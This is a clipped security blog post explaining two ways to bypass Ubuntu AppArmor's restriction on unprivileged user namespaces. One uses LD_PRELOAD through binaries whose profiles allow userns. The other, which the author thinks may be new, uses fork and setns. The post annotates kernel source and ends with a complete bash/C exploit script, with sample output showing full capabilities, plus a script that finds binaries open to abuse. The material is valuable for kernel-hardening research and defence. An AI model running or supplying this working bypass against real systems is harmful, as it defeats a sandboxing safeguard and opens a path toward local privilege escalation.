---
title: "[Ubuntu - Apparmor] Bypassing restrict_unprivileged_userns with fork + setns"
source: https://nasm.re/posts/apparmor_bypass/
source_host: nasm.re
clip_date: 2026-12-29T10:23:17+08:00
trace_id: 17abcf4b-4eb6-448d-a525-f74a5fec64ce
content_hash: 12fcc53565f32c17749b3882ff64c758a101b9e1184260c793c7058e8acf4f94
status: synced
tags: []
series: null
feed_source: nasm.re·内核/移动漏洞
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44575244-d011-817b-acc8-f659f7837c6c
ioc: null
---

Ubuntu has always been very messy dealing with the user namespace restrictions. The goal was to reduce the attack surface to unprivileged users. But historically, there has been several bypasses, especially this one. The code I comment in this post comes from the ubuntu patches, its not linux upstream.

The first technique is not new at all, it has been discovered by [Qualys researchers](https://blog.qualys.com/vulnerabilities-threat-research/2025/03/27/qualys-tru-discovers-three-bypasses-of-ubuntu-unprivileged-user-namespace-restrictions) first but still works nowadays as long as you can take advantage of certain binaries which have the `userns` policy enabled in their apparmor profile.

The second bypass with `setns` does not need any installed binaries with `users` allowance and is (maybe?) new and works even with both `kernel.apparmor_restrict_unprivileged_userns=1` and `kernel.apparmor_restrict_unprivileged_unconfined=1` enabled.

A profile is a named policy unit loaded by apparmor_parser. It describes and is linked to one or more executable paths and contains rules for files, capabilities and other operations. A profile also has a mode/flags, for example:

```bash
# /etc/apparmor.d/crun

abi <abi/4.0>,
include <tunables/global>

profile crun /usr/bin/crun flags=(unconfined) {
  userns,

  # Site-specific additions and overrides. See local/README for details.
  include if exists <local/crun>
}
```

A label represents the policies attached to a profile, for example for crun:

```
struct aa_label {
    vec[0] = &crun_profile
    vec[1] = &ns_unconfined_profile
    size = 2
}
```

`/proc/self/attr/current` will print: `crun//&unconfined` (stacked label). //& is the separator for profile stacking. The permissions are the intersection of both profiles permissions.

An unconfined profile has basically no specific restrictions.

## userns creation + aa_unprivileged_userns_restricted

First you need to understand how apparmor handles the userns creation, when a process creates a namespace, `apparmor_userns_create` is called:

```go
static int apparmor_userns_create(const struct cred *new_cred)
{
	struct aa_label *label;
	struct aa_profile *profile;
	int error = 0;

	label = begin_current_label_crit_section();
	/* remove unprivileged_userns_restricted check when unconfined is updated */
	if (aa_unprivileged_userns_restricted ||
	    label_mediates(label, AA_CLASS_NS)) {
		struct aa_label *new;
		DEFINE_AUDIT_DATA(ad, LSM_AUDIT_DATA_TASK, AA_CLASS_NS,
				  OP_USERNS_CREATE);
		ad.subj_cred = current_cred();

		new = fn_label_build(label, profile, GFP_KERNEL,
				aa_profile_ns_perm(profile, &ad,
						   AA_USERNS_CREATE));
		if (IS_ERR(new)) {
			error = PTR_ERR(new);
		} else if (new && cred_label(new_cred) != new) {
			aa_put_label(cred_label(new_cred));
			set_cred_label(new_cred, new);
		} else {
			aa_put_label(new);
		}
	}
	end_current_label_crit_section(label);

	return error;
}
```

Apparmor calls `aa_profile_ns_perm` which will return the new credentials to apply based on the profile rules:

```rust
struct aa_label *aa_profile_ns_perm(struct aa_profile *profile,
				    struct apparmor_audit_data *ad,
				    u32 request)
{
	struct aa_ruleset *rules = profile->label.rules[0];
	struct aa_label *new;
	struct aa_perms perms = { };
	aa_state_t state;

	ad->subj_label = &profile->label;
	ad->request = request;
	int error;


	/* TODO: rework unconfined profile/dfa to mediate user ns, then
	 * we can drop the unconfined test
	 */
	state = RULE_MEDIATES(rules, ad->class);
	if (!state) {
		/* TODO: this gets replaced when the default unconfined
		 * profile dfa gets updated to handle this
		 */
		if (profile_unconfined(profile) &&
		    profile == profiles_ns(profile)->unconfined) {
			if (!aa_unprivileged_userns_restricted ||
			    ns_capable_noaudit(current_user_ns(),
					       CAP_SYS_ADMIN))
				return aa_get_newest_label(&profile->label);
			ad->info = "User namespace creation restricted";
			/* unconfined unprivileged user */
			/* don't just return: allow complain mode to override */
// hardcode unconfined transition for now
			new = aa_label_parse(&profile->label,
					     "unprivileged_userns", GFP_KERNEL,
					     true, false);
			if (IS_ERR(new)) {
				ad->info = "Userns create restricted - failed to find unprivileged_userns profile";
				ad->error = PTR_ERR(new);
				ad->ns.target = "unprivileged_userns";
				new = NULL;
				perms.deny |= request;
				goto hard_coded;
			}
			ad->info = "Userns create - transitioning profile";
			perms.audit = request;
			perms.allow = request;
			goto hard_coded;
// once we have special unconfined profile, jump to ns_x_to_label()
// end hardcode
		} else if (!aa_unprivileged_userns_restricted_force) {
			return aa_get_newest_label(&profile->label);
		}
		/* continue to mediation */
	}

  perms = *aa_lookup_perms(rules->policy, state);
	new = ns_x_to_label(profile, perms.xindex, &ad->ns.target, &ad->info);
	if (IS_ERR(new)) {
		ad->error = PTR_ERR(new);
		new = NULL;
		perms.deny |= request;
	} else if (!new) {
		/* no transition - not done in x_to_label so we can track */
		new = aa_get_label(&profile->label);
	} else {
hard_coded:
		ad->peer = new;
	}
	if (aa_unprivileged_userns_restricted_complain)
		perms.complain = ALL_PERMS_MASK;
	// TODO: nnp
	// TODO: complain mode support for transitions

	aa_apply_modes_to_perms(profile, &perms);
	error = aa_check_perms(profile, &perms, request, ad, audit_ns_cb);
	if (error) {
		aa_put_label(new);
		return ERR_PTR(error);
	} else if (!new) {
		/* would only happen if complain mode changed error,
		 * which should not happen.
		 */
		return ERR_PTR(ad->error);
	}
	return new;
}
```

If the current profile is the global unconfined profile and has no userns rule, and the process lacks `CAP_SYS_ADMIN` in its current user namespace + `kernel.apparmor_restrict_unprivileged_userns=1` is enabled, `aa_profile_ns_perm()` returns the separate hardcoded `unprivileged_userns` profile (with `perms.allow = request`) instead of the current label. That profile has userns, but also `audit deny capability` and `audit deny change_profile`, so capabilities inside the new user namespace are denied.

If a profile a `userns` rule in its profile, mediation succeeds and the process keeps its current label (usually flags=(unconfined)) enabling full capabilities in the new namespace.

## apparmor_restrict_unprivileged_unconfined

`apparmor_restrict_unprivileged_unconfined` is made to mitigate self-directed profile changes with `aa-exec` but it has been patched so I will not dig this in this blog post.

## Path-based transition

In this discussion we discuss the path-based profile transition technique with LD_PRELOAD.

As we saw earlier certain binaries have `userns` permission, and some of them are actually executable by users, for example on deepseek made me this small script which finds the binaries with `userns` permission which dynamically linked and non-setuid executables. And I think you already know what I mean by that.

We can just `LD_PRELOAD` these and take advantage of the `userns` permission. For example on my machine I got:

```
$ bash scripts/list-userns.sh
rootlesskit              /usr/bin/rootlesskit
slirp4netns              /usr/bin/slirp4netns
vscode                   /usr/share/code/code
zoom                     /opt/zoom/ZoomWebviewHost
```

The most important part is here:

```rust
if (profile_unconfined(profile)) {
	/* Search for an attachment matching the NEW executable. */
	new = find_attach(bprm, profile->ns,
			  &profile->ns->base.profiles, name, &info);

	if (new)
		return new;

	/* No matching attachment: retain the CURRENT profile. */
	return aa_get_newest_label(&profile->label);
}
```

When a binary is executed from one of the binaries I just mentioned, the `userns` permission is already loaded and the current profile is retained. That is how we can reach a userns by abusing binaries with the `userns` permission.

This technique has already been reported by Qualys and has never been patched (which is understandable), but some profiles restrict their child to inherit users permissions which mitigates the execve we could do in the LD_PRELOAD, but we can embed the exploit in the LD_PRELOAD itself as well.

## More general bypass (new?)

I happened to find a more general bypass. As we saw in `apparmor_userns_create`, an unconfined profile can create unpriv userns but cannot overwrite its own `uid_map` itself (`audit deny capability`) which prevents the reachability of a lot of attack surfaces reachable through user namespaces.

To circumvent this we can just:

-   fork and create an unpriv userns
-   overwite `setgroups`, `uid_map` and `gid_map` of the child process through /proc/
-   open child's unpriv userns `/proc/<childpid>/ns/user`
-   `setns(nsfd, CLONE_NEWUSER)` in the parent
-   WIN

When we call `setns()` on the opened user namespace fd, `userns_install()` is called. Unlike `create_user_ns()`, this path does not invoke the `userns_create` LSM hook (`apparmor_userns_create()`), so the transition to unprivileged_userns never happens and our original AppArmor label (unconfined) is preserved.

```kotlin
static int userns_install(struct nsset *nsset, struct ns_common *ns)
{
	struct user_namespace *user_ns = to_user_ns(ns);
	struct cred *cred;

	/* Don't allow gaining capabilities by reentering
	 * the same user namespace.
	 */
	if (user_ns == current_user_ns())
		return -EINVAL;

	/* Tasks that share a thread group must share a user namespace */
	if (!thread_group_empty(current))
		return -EINVAL;

	if (current->fs->users != 1)
		return -EINVAL;

	/*
	 * Joining grants CAP_SYS_CHROOT in @user_ns, which lets a chrooted
	 * caller leave its chroot. Ask for CAP_SYS_CHROOT in the caller's
	 * user namespace then, like chroot() does.
	 */
	if (current_chrooted() &&
	    !ns_capable(current_user_ns(), CAP_SYS_CHROOT))
		return -EPERM;

	if (!ns_capable(user_ns, CAP_SYS_ADMIN))
		return -EPERM;

	/* Don't hand back CAP_SETFCAP to a root task that gave it up. */
	if (cred_borrows_setfcap(current_cred(), user_ns))
		return -EPERM;

	cred = nsset_cred(nsset);
	if (!cred)
		return -EINVAL;

	put_user_ns(cred->user_ns);
	set_cred_user_ns(cred, get_user_ns(user_ns));

	if (set_cred_ucounts(cred) < 0)
		return -EINVAL;

	return 0;
}
```

Calling `set_cred_user_ns()` gives us full capabilities in the target userns while preserving our original AppArmor label (unconfined).

We get the credentials of the target ns without the restrictions applied on its profile!

Example:

```bash
$ sysctl -a 2>/dev/null | grep -E "userns|unconfined"
kernel.apparmor_restrict_unprivileged_unconfined = 1
kernel.apparmor_restrict_unprivileged_userns = 1
kernel.unprivileged_userns_clone = 1
$ ./scripts/run-lpe-userns-bypass.sh /bin/grep -E '^Cap(Eff|Prm|Bnd)' /proc/self/status
CapPrm:	000001ffffffffff
CapEff:	000001ffffffffff
CapBnd:	000001ffffffffff
```

To use this bypass we need `kernel.unprivileged_userns_clone=1` and `user.max_user_namespaces > 0` though. Otherwise `unshare(CLONE_NEWUSER)` will fail in the child. Tested on stock Ubuntu 26.

## Appendix

Finding the binaries you can abuse with LD_PRELOAD on your system:

```bash
#!/bin/bash
# List dynamically linked, non-setuid executables whose AppArmor profile
# has flags=(unconfined) and a userns rule.
for f in /etc/apparmor.d/*; do
  [ -f "$f" ] || continue
  grep -Eq 'flags=\([^)]*unconfined' "$f" &&
  grep -Eq '^[[:space:]]*userns[[:space:]]*,' "$f" || continue
  re='^[[:space:]]*profile[[:space:]]+([^[:space:]]+)[[:space:]]+(.+)[[:space:]]+flags=\(([^)]*)\)'
  while IFS= read -r line; do
    [[ $line =~ $re ]] || continue
    [[ ${BASH_REMATCH[3]} == *unconfined* ]] || continue
    name=${BASH_REMATCH[1]}
    for pat in ${BASH_REMATCH[2]}; do
      [[ $pat == /* && $pat != *@* ]] || continue
      for bin in $(eval echo "$pat"); do
        [[ -f $bin && -x $bin && ! -u $bin && ! -g $bin ]] || continue
        file -b "$bin" 2>/dev/null | grep -q 'dynamically linked' || continue
        printf '%-24s %s\n' "$name" "$bin"
      done
    done
  done < <(grep -E '^[[:space:]]*profile[[:space:]]' "$f")
done | sort -u
```

Final code:

```bash
#!/bin/bash
# Needs only gcc at build time and a global CLONE_NEWUSER allowance
# (kernel.unprivileged_userns_clone=1, default on Ubuntu).
#
# Usage: run-lpe-userns-bypass.sh <target-binary> [args...]
set -euo pipefail

[ $# -ge 1 ] || { echo "usage: $0 <target-binary> [args...]" >&2; exit 2; }
[ -f "$1" ] && [ -x "$1" ] || { echo "not executable: $1" >&2; exit 2; }
command -v gcc >/dev/null 2>&1 || { echo "gcc is required to build the helper" >&2; exit 2; }

D=$(mktemp -d "${TMPDIR:-/tmp}/ua-bypass.XXXXXX")
trap 'rm -rf "$D"' EXIT

cat > "$D/helper.c" <<'EOF'
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

static void wrfile(const char *p, const char *s) {
  int fd = open(p, O_WRONLY | O_CLOEXEC);
  if (fd < 0) { perror(p); _exit(10); }
  size_t n = strlen(s);
  if (write(fd, s, n) != (ssize_t)n) { perror("write"); _exit(11); }
  close(fd);
}

int main(int argc, char **argv) {
  if (argc < 2) return 2;
  int syncfd[2];
  if (pipe(syncfd) != 0) { perror("pipe"); return 1; }
  uid_t u = getuid();
  gid_t g = getgid();
  pid_t pid = fork();
  if (pid < 0) { perror("fork"); return 1; }

  if (pid == 0) {
    close(syncfd[0]);
    if (unshare(CLONE_NEWUSER) != 0) { perror("child unshare"); _exit(12); }
    if (write(syncfd[1], "r", 1) != 1) _exit(13);
    for (;;) pause();
  }

  close(syncfd[1]);
  char c;
  if (read(syncfd[0], &c, 1) != 1) { kill(pid, SIGKILL); return 14; }
  close(syncfd[0]);

  // Parent is ns->owner (euid == ns->owner in init_user_ns), which cap_capable()
  // treats as having all caps over the child userns.
  char p[256], map[64];
  snprintf(p, sizeof p, "/proc/%d/setgroups", pid);
  wrfile(p, "deny\n");
  snprintf(p, sizeof p, "/proc/%d/uid_map", pid);
  snprintf(map, sizeof map, "0 %u 1\n", u);
  wrfile(p, map);
  snprintf(p, sizeof p, "/proc/%d/gid_map", pid);
  snprintf(map, sizeof map, "0 %u 1\n", g);
  wrfile(p, map);

  // Open child's ns
  snprintf(p, sizeof p, "/proc/%d/ns/user", pid);
  int nsfd = open(p, O_RDONLY | O_CLOEXEC);
  if (nsfd < 0) { perror("open ns"); kill(pid, SIGKILL); return 15; }
  kill(pid, SIGKILL);
  waitpid(pid, NULL, 0);

  // setns(userns) calls userns_install() -> set_cred_user_ns(), which sets full
  // caps for the namespace but never invokes userns_create
  if (setns(nsfd, CLONE_NEWUSER) != 0) { perror("setns"); return 16; }
  close(nsfd);

  execvp(argv[1], &argv[1]); // priv userns
  perror("execvp");
  return 127;
}
EOF

gcc -O2 -Wall -o "$D/helper" "$D/helper.c"
"$D/helper" "$@"
```
